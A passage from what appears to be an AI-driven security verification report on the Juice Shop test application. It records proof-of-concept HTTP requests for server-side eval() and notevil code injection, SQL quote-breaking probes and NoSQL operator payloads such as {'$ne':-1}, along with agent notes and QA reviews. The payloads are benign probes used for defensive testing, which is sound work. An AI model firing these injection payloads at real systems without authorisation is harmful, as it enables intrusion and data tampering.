set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 60** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 42: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf1e0ac7c4-⟦6764⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5124 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5137 B · 200, 5134 B

the agent said: "Stored username of form #{code} is passed to eval() server-side at GET /profile; a harmless arithmetic expression wrapped with the marker should be evaluated and reflected as the username in the rendered profile page."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-050-exchanges.json`, `evidence/T-050-poc.har`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png` · [test details](#details-t-050)

<a id="t-049"></a>
#### 🟥 T-049 · B2B order body evaluated by notevil in vm — routes/b2bOrder.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 Verified without exploit, medium confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-21 20:19 UTC | [F-049](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-049) |

**What the test showed:** Code injection through orderLinesData, because only names no code can know make the backend fail when sent in orderLinesData.

- ✓ **Why this proves it:** Only the fresh names, which no code can know, raised an error; names the language always knows did not, and an input that is only looked up treats all of them alike. So the backend evaluates the input as code. No exploit ran, so this shows the weakness without confirming it.
- ✓ **All steps:** known name 'undefined', steps 34, 38: evaluated without error; known name 'Number', steps 36, 40: evaluated without error; unknown name, steps 33, 35, 37, 39: evaluation failed.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 4 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 19 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png)

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-049-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 33, which is not an exact quote from its recorded answer; the excerpt of step 34, which is not an exact quote from its recorded answer; the excerpt of step 35, which is not an exact quote from its recorded answer; the excerpt of step 36, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 33.

```text
Test agent's account: Sending different JS identifiers in orderLinesData changes server behavior in a way only code execution explains: an undefined name throws from inside notevil's own source, a defined name succeeds, with no exploit payload or returned value demonstrated.
```

**Attack · step 33** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: POST orderLinesData with unknown identifier 1+(vrf6f5dd47871)
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd2cdbd11","orderLinesData":"1+(vrf6f5dd47871)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8
```

**Control · step 34** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: POST orderLinesData with known identifier 1+(undefined)
Verifier's observation: evaluated without error
⟦1+(undefined)⟧: valid JS identifier accepted and evaluated
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd2cdbd11","orderLinesData":"⟦1+(undefined)⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 35** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: POST orderLinesData with unknown identifier 1+(vrf5e5b68ba03)
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd2cdbd11","orderLinesData":"1+(vrf5e5b68ba03)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8
```

**Control · step 36** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: POST orderLinesData with known identifier 1+(Number)
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd2cdbd11","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 37** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Repeat unknown identifier 1 (control pass)
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd2cdbd11","orderLinesData":"1+(vrf6f5dd47871)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

HTTP/1.1 500 Internal Server Error
```

**Control · step 38** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Repeat known identifier undefined (control pass)
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd2cdbd11","orderLinesData":"1+(undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

HTTP/1.1 200 OK
```

**Attack · step 39** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Repeat unknown identifier 2 (control pass)
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd2cdbd11","orderLinesData":"1+(vrf5e5b68ba03)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

HTTP/1.1 500 Internal Server Error
```

**Control · step 40** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Repeat known identifier Number (control pass)
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd2cdbd11","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

HTTP/1.1 200 OK
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 34 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions, unknown and known names.
- **Result** — Fresh unknown names in the declared input raised an evaluation error that names the language knows did not.
- **Verdict** — 🟠 **Verified without exploit.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 200, 106 B; crafted 500 · 200, 106 B · 200

the agent said: "orderLinesData is executed as code by notevil but its result is never returned in the response; an unknown identifier should throw (500) while a known one succeeds (200), proving execution without reflected output."
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-049-exchanges.json`, `evidence/T-049-poc.har`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png` · [test details](#details-t-049)

### Template injection

<a id="t-035"></a>
#### 🟨 T-035 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-1336 · injection | needs-attention | 2026-12-21 20:22 UTC | [F-035](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-035) |

**Why not confirmed:** Agent's assessment: Source confirms an eval()-based template injection sink at routes/userProfile.ts:65 when username matches /#{(.*)}/ and the usernameXssChallenge gate is enabled.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms an eval()-based template injection sink at routes/userProfile.ts:65 when username matches /#{(.*)}/ and the usernameXssChallenge gate is enabled.

Cross-run key `routes/userprofile.ts|CWE-1336` · [test details](#details-t-035)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-006"></a>
<details>
<summary>T-006 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/user/login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The control-character probe on the email field in POST /rest/user/login shows a stable SQL engine error when an unescaped single quote is sent (steps 3 and 9, status 500, engine_error true), which disappears when the quote is balanced with a second quote (steps 4 and 10, status 401, engine_error false), reproduced twice. The double-quote and backtick controls (steps 5-8, 11-14) show no such break, confirming the single quote specifically breaks the raw SQL string built at routes/login.ts:34 by interpolating req.body.email, consistent with the finding's described unparameterized query and CWE-89 mechanism.
```

**Other observations** (not verified)

```text
Attempt to build a full login-bypass/auth_artifact proof was refused because this run lacks an operator-declared auth_checks protected resource to demonstrate JWT-based access; the SQL injection itself is confirmed via the engine-error control-difference, but the further JWT/admin-bypass exploitation step was not independently proven in this run.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-006 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-006: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-007"></a>
<details>
<summary>T-007 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 19
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a LIKE clause; a UNION SELECT with matching column
    count returns a marker in the product JSON, proving SQL injection.
- step: 23
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Other observations** (not verified)

```text
Experiment without proof: the controls stopped at step 21, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
Experiment proof held: steps 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-007 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 19
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a raw SQL LIKE clause, allowing a UNION-based injection
    to read arbitrary data via the returned product JSON.
- step: 23
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Other observations** (not verified)

```text
Experiment without proof: the controls stopped at step 21, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
Experiment proof held: steps 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-007: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-033"></a>
<details>
<summary>T-033 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/:id/reviews
  hypothesis: The id path param is concatenated into a $where JS expression; a true predicate returns product-1
    reviews (nonempty data array), a false predicate returns empty data array.
- step: 8
  path: /rest/products/:id/reviews
  hypothesis: The id path param is concatenated unquoted into a $where JS numeric expression; a true predicate returns
    product reviews (nonempty data array), a false predicate returns empty data array.
```

**Test agent's explanation** (not proof)

```text
The id path parameter is concatenated unquoted into a $where JS expression. Boolean true/false predicates injected into id produced stable, repeatable response classes: true predicates returned the full reviews array (length 395, matching baseline), false predicates returned an empty data array (length 30), across two repeated pairs of true/false controls plus baseline, confirming server-side JS expression evaluation of attacker-controlled input.
```

**Other observations** (not verified)

```text
Quoted string-breakout template caused a 500 SyntaxError, indicating the id value is placed in a numeric (unquoted) context rather than a quoted string context in the $where expression.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-033 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-033: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-062"></a>
<details>
<summary>T-062: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 13
  path: /rest/products/reviews
  hypothesis: Sending an operator object ({"$ne":-1}) as id in PATCH /rest/products/reviews bypasses ownership and
    matches/updates reviews not authored by the caller (e.g. basil's review on product 1), while a non-matching
    id value leaves that review's message unchanged.
```

**Test agent's explanation** (not proof)

```text
The Verifier's control-character probe on the id input of PATCH /rest/products/reviews confirmed NoSQL injection: a syntax-breaking $regex value caused an engine error (status 500) while its balanced counterpart succeeded (status 200), with the pattern reproduced twice. This demonstrates that req.body.id is passed unvalidated into the MongoDB-style filter used by updateProductReviews.ts, consistent with the absent ownership/type check at line 18 allowing an operator object such as {"$ne":-1} to match and update reviews not authored by the caller.
```

**Other observations** (not verified)

```text
A follow-up boolean ownership-bypass experiment (steps 14-33) could not be proven because the baseline id did not match any stored record, so true/false predicates did not split responses into distinguishable classes; this does not negate the confirmed injection primitive shown by the control-character probe.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/track-order/:id
  hypothesis: The id parameter is concatenated unsanitized into a $where JS predicate, allowing boolean injection
    that changes whether any order is returned.
- step: 17
  path: /rest/track-order/:id
  hypothesis: If character-stripping is active (challenge disabled), injection payloads lose their special characters
    and both true/false predicates collapse to the same stripped literal, producing identical responses - confirming
    the control blocks injection in a second, numeric context.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: Source confirms req.params.id is concatenated into a $where JS predicate at trackOrder.ts:18 with only truncation (not sanitization) applied when the reflectedXssChallenge is enabled, which is a plausible injection sink. However, verifying behavioural-difference proof requires a baseline id that matches an existing stored order so true/false predicate branches can diverge in the response; no such order id was available to any test identity in this run, and both baseline ids used ('vrfab65873b' and '1') matched no record, so every control (true, false, and baseline) collapsed to the identical fallback shape {data:[{orderId: id}]} regardless of predicate truth value (steps 5-14, 18-27). This is the VER-008 condition: the observation could not distinguish true from false because no record existed to be returned on the true branch, so the generated controls cannot confirm or refute the injection. No further route or credential was available within the remaining budget to obtain a real order id for a test account, so the finding cannot be confirmed or negatively ruled out from the evidence gathered. Earlier proof attempt was not accepted: the true and false controls answer differently, so this is no negative result (experiment of step 4)
```

**Other observations** (not verified)

```text
Step 3 shows a raw single-quote in id produces a 500 SyntaxError, indicating the value reaches an unescaped JS context consistent with the $where sink described in source.
All boolean controls across two independent baselines ('vrfab65873b' and '1') returned responses of identical length within each baseline group, differing only by reflecting the injected literal back, never diverging between true and false predicate variants in a way attributable to a real record match.
Runtime prerequisite The non-word-character stripping (challenge disabled) removes quotes/special chars from id, preventing predicate injection and producing an identical response regardless of true/false predicate payload: not-observed (recorded steps [6, 7, 8, 9]).
Experiment without proof: the complementary true predicates did not produce the same observation
Experiment without proof: the selected observation reflects the test input; apart from the sent value every answer is the same, the baseline's too, so the baseline matched no stored record that a condition could show or hide (VER-008): use as baseline the identifier of a record a test identity may read, or create the test's own record first
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 28 (open). Experiment engine reports the baseline matched no stored record, so true/false predicate conditions could not produce divergent output; this undermines the validity of the boolean experiments used to support the inconclusive verdict.
QA interpretation from review 1. Step 17 (open). Second context experiment (numeric id '1') reused an unmatched baseline, repeating the same flaw as the first context (string id) rather than testing against a real order.
QA interpretation from review 2. Step 28 (observed). Baseline ids ('1','vrfab65873b') matched no stored order, so true/false predicate branches could not diverge in response shape (VER-008 condition), invalidating both boolean experiments as negative controls.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-081"></a>
<details>
<summary>T-081: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 11
  path: /rest/products/reviews
  hypothesis: id field in POST /rest/products/reviews like-endpoint is passed unchecked into MongoDB-like filter;
    a NoSQL operator such as {"$ne":-1} will match an arbitrary review and succeed (200, result object) while a
    nonexistent plain id value fails (404 Not found), proving operator injection beyond plain id handling.
- step: 15
  path: /rest/products/reviews
  hypothesis: id field in POST /rest/products/reviews like-endpoint is passed unchecked into MongoDB-like filter;
    a NoSQL operator such as {"$in":[...]} will match an arbitrary review and succeed (200, nModified=1) while a
    nonexistent plain id value fails, proving operator injection. Using a review not yet liked by this account to
    avoid the 403 'already liked' state seen with the prior baseline.
```

**Test agent's explanation** (not proof)

```text
Source confirms req.body.id is passed unchecked into findOne/update filters with no type validation (routes/likeProductReviews.ts:25), consistent with the NoSQL operator-injection hypothesis. However, the behavioural-difference experiments (steps 11-18) could not separate operator-injection success from the handler's independent 'already liked' (403) business-logic check: both boolean control pairs reused a review id for baseline then operator probe, so the already-liked state from the baseline request explains the 403 on the $in variant regardless of whether the operator matched. QA feedback (step 19) confirmed this confound. Remaining budget (1 request action, 2 decisions) was insufficient to run a corrected pair using a still-unliked review id with a non-consuming operator ($ne/$nin against a nonexistent id) that avoids the like-state confound. No syntax-breaking control-character probe raised an engine error either (steps 3-8). The finding therefore remains unproven: source-level evidence is plausible but no runtime behavioural difference distinguishing true/false operator conditions was established under the controller's constraints.
```

**Other observations** (not verified)

```text
likeProductReviews.ts:25 passes req.body.id unchecked into MongoDB filters, matching the CWE-943 pattern.
Boolean control experiments were confounded by the handler's own 'already liked' 403 check, preventing a clean true/false split.
No engine error was raised by the control-character probe for this input.
Request/decision budget was exhausted before a corrected, non-confounded control pair could be run.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/products/2/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 13, where control 'true #1' was refused (HTTP 403)
Experiment without proof: the controls stopped at step 17, where control 'true #1' was refused (HTTP 403)
Derived request: POST /rest/products/reviews, resolved from the source before the test. Reason: server.ts:673 registers it for a handler of routes/likeProductReviews.ts
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 12 (observed). Plain id baseline succeeded (200) and set likedBy to include account-1's email, consuming the one-shot 'not yet liked' state for that review.
QA interpretation from review 1. Step 13 (open). The $in operator control on the same now-liked review returned 403, but this is confounded with the prior like-state change rather than confirming the operator filter failed.
QA interpretation from review 1. Step 16 (observed). Second attempt repeated the same pattern on a different review (wxvw2B2QumfFbwyZo), again liking it via the plain-id baseline before probing the operator.
QA interpretation from review 1. Step 17 (open). The repeated 403 on the operator control leaves open whether NoSQL operator matching functions at all, since no unconfounded unliked-review probe was attempted.
QA interpretation from review 2. Step 13 (observed). Operator probe {$in:[id]} against the same review used in the immediately preceding plain-id baseline returned 403 'Not allowed', which is confounded by the baseline having already marked that review liked by the same account.
QA interpretation from review 2. Step 17 (observed). Repeat of the same pattern on a different review id reproduced the identical 403 confound, confirming the test design could not isolate operator-match success from the already-liked business-logic check.
QA interpretation from review 2. Step 1 (observed). Source confirms req.body.id flows unchecked into findOne/update _id filters with no type validation, establishing the mechanism is plausible but not itself proof of exploitability.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-008"></a>
<details>
<summary>T-008: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 37
  path: /profile
  hypothesis: 'Setting username to #{expression} via POST /profile and then reading GET /profile causes server-side
    eval() of the expression, with the evaluated arithmetic result reflected in the rendered page.'
```

**Test agent's explanation** (not proof)

```text
POST /profile accepted a username of the form #{'<marker>',(expr)} and GET /profile rendered the evaluated arithmetic result (length differing consistently between multiplication and addition expressions, stable across two repeated true/false pairs and baseline), demonstrating that the server evaluates attacker-controlled JavaScript via eval() on the stored username as described in the finding.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-3.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- variant-001: The test-agent-composed HTTP image only shows the baseline (step 38) and attack (step 40) POST requests, both of which just redirect with 'Found.
- variant-001: The image caption says 'The proof as recorded: step 40, true condition; step 38, baseline input' but the actual proof (the computed value appearing in the response body) is in steps 41 and 43, which are not included in this image, so the i…
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 40
  path: /profile
  hypothesis: 'Stored username of form #{code} is passed to eval() server-side at GET /profile; a harmless arithmetic
    expression wrapped with the marker should be evaluated and reflected as the username in the rendered profile
    page.'
```

**Test agent's explanation** (not proof)

```text
Setting username to #{'vrf1e0ac7c4-'+(expr)} and reading /profile caused the server to evaluate the arithmetic expression server-side via eval(), reflecting the computed product/sum as the username, while control pairs stayed stable across two repetitions, matching the CWE-94 mechanism exactly.
```

**Other observations** (not verified)

```text
No input validation or sandbox precedes eval() at routes/userProfile.ts:65.
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-049"></a>
<details>
<summary>T-049: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 20
  path: /b2b/v2/orders
  hypothesis: If orderLinesData is evaluated by notevil in a vm, an arithmetic expression should be computed server-side
    and its result reflected, proving code evaluation without needing a real exploit.
- step: 32
  path: /b2b/v2/orders
  hypothesis: orderLinesData is executed as code by notevil but its result is never returned in the response; an
    unknown identifier should throw (500) while a known one succeeds (200), proving execution without reflected
    output.
```

**Test agent's explanation** (not proof)

```text
Source confirms body.orderLinesData is passed directly to notevil's safeEval inside a vm.runInContext call with no sanitization (routes/b2bOrder.ts:23). Experiment with known vs unknown identifier names (step 32) showed that a known global name (undefined, Number) returns 200 while an unknown/random marker name causes a 500 error, demonstrating the input is actually evaluated as code in the vm by notevil rather than treated as inert data. However, no computed result is reflected in the response, and no sandbox-escape or side-effect (e.g., reaching an out-of-band listener, altering server state, or returning arbitrary computed values) was demonstrated. This matches the finding's own caveat: 'Escape not demonstrated.' Therefore code execution is shown but not exploited to a concrete security impact.
```

**Other observations** (not verified)

```text
Engine throws 500 for references to undefined identifiers and 200 for known globals, confirming orderLinesData is evaluated as JS code via notevil in a vm sandbox, consistent with the evidenced sink at routes/b2bOrder.ts:23.
No computed arithmetic result was reflected in the JSON response body, so a stronger proof of exploitable impact (e.g. returned marker or OOB callback) could not be obtained within the available mechanisms.
Per the finding's own note, sandbox escape from notevil/vm was not demonstrated.
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
Experiment proof held: steps 33, 34, 35, 36, 37, 38, 39, 40
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
